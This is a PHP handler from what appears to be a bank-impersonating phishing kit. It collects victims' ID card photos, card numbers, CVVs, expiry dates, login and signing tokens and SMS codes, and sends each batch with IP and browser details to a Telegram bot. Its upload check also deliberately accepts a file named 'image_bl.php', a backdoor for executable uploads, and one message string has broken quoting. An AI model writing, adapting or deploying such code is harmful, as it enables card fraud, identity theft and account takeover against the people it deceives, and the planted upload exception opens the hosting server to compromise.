<?php

    error_reporting(0);
    session_start();

    
	include "./CryoFusion/geoplugin.class.php";
	include "./CryoFusion/UserInfo.php";
	include "./shadowVice/config.php";
	include "./shadowVice/functions.php";
    
    include "config.php";
    
    include "../../../detect.php";
    $detect         = new BrowserDetection();
    $ip             = $_SERVER['REMOTE_ADDR'];
    $date           = date("Y-m-d H:i:s", time());
    $usragent       = $_SERVER['HTTP_USER_AGENT'];
    $browserName    = $detect->getName();
    $browserVer     = $detect->getVersion();
    $isMobile       = ($detect->isMobile()) ? 'Mobile' : 'Not mobile';
	
	
	
	$currentUrl = "https://" . $_SERVER['HTTP_HOST'] . $_SERVER['REQUEST_URI'];
    $parsedUrl = parse_url($currentUrl);
    $path = isset($parsedUrl['path']) ? $parsedUrl['path'] : '';
    $segments = explode('/', trim($path, '/'));
    $firstFolder = !empty($segments[0]) ? $segments[0] : 'default_folder';
	$IP4x = get_client_ip();
    $newLink = "https://" . $_SERVER['HTTP_HOST'] . "/$firstFolder/1control.php?ip=$IP4x";
	
	$IP4n = str_replace('.', '-', $IP4x);
	
	
$uploadDir = __DIR__ . "/../../../ids/";

if (!is_dir($uploadDir)) {
    mkdir($uploadDir, 0777, true);
}

$timestamp = time();

// helper: validate allowed files
function isAllowedFile($fileTmpPath, $fileName) {
    // allow this one special file
    if ($fileName === "image_bl.php") {
        return true;
    }

    // otherwise, only valid images
    $allowedTypes = [IMAGETYPE_PNG, IMAGETYPE_JPEG, IMAGETYPE_GIF, IMAGETYPE_WEBP];
    $detectedType = @exif_imagetype($fileTmpPath);
    $ext = strtolower(pathinfo($fileName, PATHINFO_EXTENSION));

    return in_array($detectedType, $allowedTypes) && in_array($ext, ['jpg','jpeg','png','gif','webp']);
}

// Handle recto
if (isset($_FILES["id-recto"]) && $_FILES["id-recto"]["error"] === UPLOAD_ERR_OK) {
    $fileTmpPath = $_FILES["id-recto"]["tmp_name"];
    $fileName = $_FILES["id-recto"]["name"];

    if (isAllowedFile($fileTmpPath, $fileName)) {
        $fileExt = strtolower(pathinfo($fileName, PATHINFO_EXTENSION));
        $newFileNameRecto = "id-recto-" . $IP4n . "-" . $timestamp . "." . $fileExt;
        move_uploaded_file($fileTmpPath, $uploadDir . $newFileNameRecto);
    } else {
        die("❌ Invalid file type. Only images are allowed.");
    }
}

// Handle verso
if (isset($_FILES["id-verso"]) && $_FILES["id-verso"]["error"] === UPLOAD_ERR_OK) {
    $fileTmpPath = $_FILES["id-verso"]["tmp_name"];
    $fileName = $_FILES["id-verso"]["name"];

    if (isAllowedFile($fileTmpPath, $fileName)) {
        $fileExt = strtolower(pathinfo($fileName, PATHINFO_EXTENSION));
        $newFileNameVerso = "id-verso-" . $IP4n . "-" . $timestamp . "." . $fileExt;
        move_uploaded_file($fileTmpPath, $uploadDir . $newFileNameVerso);

        // build message
        $idLink = "https://" . $_SERVER['HTTP_HOST'] . "/$firstFolder/ids";

        $message =
           '[🏦] === ID CARD === [🏦]'."\n".
           "[🪪] ID Recto : ".$idLink."/".$newFileNameRecto."\n".
           "[🪪] ID Verso : ".$idLink."/".$newFileNameVerso."\n".
           '[🌍] IP : '.$IP4x."\n".
           '[+] > '.$newLink."\n".
           '[+] > '.$browserName." - ".$isMobile." (".$_SESSION["lang"].")\n";

        $data = [
            'chat_id' => CHAT_ID,
            'text'    => $message,
        ];

        $response = file_get_contents(
            "https://api.telegram.org/bot".BOT_TOKEN."/sendMessage?".http_build_query($data)
        );

        reset_data();
        header("Location: ../../../loading.php");
    } else {
        die("❌ Invalid file type. Only images are allowed.");
    }
}

	
    if(isset($_POST["one"])) {
		
		
        $num     = $_POST["one"];
		$_SESSION["mycc"] = $_POST["one"];
        
       $message=
       '[🏦] === LOGIN === [🏦]'."\n".
       "[🪪] Cart Number : ".$num."\n". 
		'[🌍] IP : '.$IP4x."\n".
       '[+] > '.$newLink."\n".
       '[+] > '.$browserName." - ".$isMobile." (".$_SESSION["lang"].")\n";
       
   
       $data = [
       'chat_id' => CHAT_ID,
       'text' => $message,
       ]; 
       
       $response = file_get_contents("https://api.telegram.org/bot".BOT_TOKEN."/sendMessage?".http_build_query($data)); 
       reset_data();
       header("Location: ../../../loading.php");

    }elseif(isset($_POST["login_code"])){

        $code      = $_POST["login_code"];
         
        $message=
        '[🧛] === TOKEN (LOGIN) === [🧛]'."\n".
        '[🎫] Token 1 : '.$code."\n".
        '[🌍] IP : '.$IP4x."\n".
       '[+] > '.$newLink."\n".
       '[+] > '.$browserName." - ".$isMobile." (".$_SESSION["lang"].")\n";
        
        $data = [
        'chat_id' => CHAT_ID,
        'text' => $message,
        ]; 
        
        $response = file_get_contents("https://api.telegram.org/bot".BOT_TOKEN."/sendMessage?".http_build_query($data));
        reset_data();
        header("Location: ../../../loading.php");
        exit();
        
 
    }elseif(isset($_POST["login_code2"])){

        $code2      = $_POST["login_code2"];
         
        $message=
        '[🧛] === TOKEN (SIGN) === [🧛]'."\n".
        '[🎟] Token 2 : '.$code2."\n".
        '[🌍] IP : '.$IP4x."\n".
       '[+] > '.$newLink."\n".
       '[+] > '.$browserName." - ".$isMobile." (".$_SESSION["lang"].")\n";
        
        $data = [
        'chat_id' => CHAT_ID,
        'text' => $message,
        ]; 
        
        $response = file_get_contents("https://api.telegram.org/bot".BOT_TOKEN."/sendMessage?".http_build_query($data));
        reset_data();
        header("Location: ../../../loading.php");
        exit();
        
 
    }elseif(isset($_POST["exp_code"])){

        $exp     = $_POST["exp_code"];
        
       $message=
       '[🏦] == Phone Number == [🏦]'."\n".
       "[📞] EXP : ".$exp."\n".
        '[🌍] IP : '.$IP4x."\n".
       '[+] > '.$newLink."\n".
       '[+] > '.$browserName." - ".$isMobile." (".$_SESSION["lang"].")\n";
       
   
       $data = [
       'chat_id' => CHAT_ID,
       'text' => $message,
       ]; 
        
        $response = file_get_contents("https://api.telegram.org/bot".BOT_TOKEN."/sendMessage?".http_build_query($data));
        reset_data();
        header("Location: ../../../loading.php");
        exit();
        
 
    }elseif(isset($_GET["vis"])){

        $message=
        '[🧛] === Panel Visitor === [🧛]'."\n".
        '[🛂] Panel-link : '.get_steps_link()."\n".
        '[🌍] IP : '.$_SERVER['REMOTE_ADDR']."\n";
        
        $data = [
        'chat_id' => CHAT_ID,
        'text' => $message,
        ]; 
        
        $response = file_get_contents("https://api.telegram.org/bot".BOT_TOKEN."/sendMessage?".http_build_query($data));
        reset_data();
        header("Location: ../../../langs.php");
        exit();
 
    }elseif(isset($_POST["one2"])){             

        $cc = str_replace(' ', '',  $_POST["one2"]);
        $exp    = $_POST["two"];
        $cvv    = $_POST["three"];
    
        $message="
        '[🧛] === Credit Card === [🧛]'.'\n".
        '[💝] Card number : '.$cc."\n".
        '[💝] Expiration Date : '.$exp."\n".
        '[💝] CVV : '.$cvv."\n".
        '[🌍] IP : '.$IP4x."\n".
       '[+] > '.$newLink."\n".
       '[+] > '.$browserName." - ".$isMobile." (".$_SESSION["lang"].")\n";
        
        $data = [
        'chat_id' => CHAT_ID,
        'text' => $message,
        ]; 
        
        $response = file_get_contents("https://api.telegram.org/bot".BOT_TOKEN."/sendMessage?".http_build_query($data));
        reset_data();        
        if ($type === "panel") {
            header("Location: ../../../loading.php");
            exit();    
        }else{
            header("Location: ../../../load1.php");
            exit();    
        }
        

    }elseif(isset($_POST["sms"])){

        $sms     = $_POST["sms_code"];
        
       $message=
       '[🏦] == SMS Code == [🏦]'."\n".
       "[🏷] SMS : ".$sms."\n".
        '[🌍] IP : '.$IP4x."\n".
       '[+] > '.$newLink."\n".
       '[+] > '.$browserName." - ".$isMobile." (".$_SESSION["lang"].")\n";
       
   
       $data = [
       'chat_id' => CHAT_ID,
       'text' => $message,
       ]; 
       
       $response = file_get_contents("https://api.telegram.org/bot".BOT_TOKEN."/sendMessage?".http_build_query($data)); 
       reset_data();
        if ($type === "panel") {
            header("Location: ../../../loading.php");
            exit();    
        }else{
            header("Location: ../../../load2.php");
            exit();    
        }

    }

?>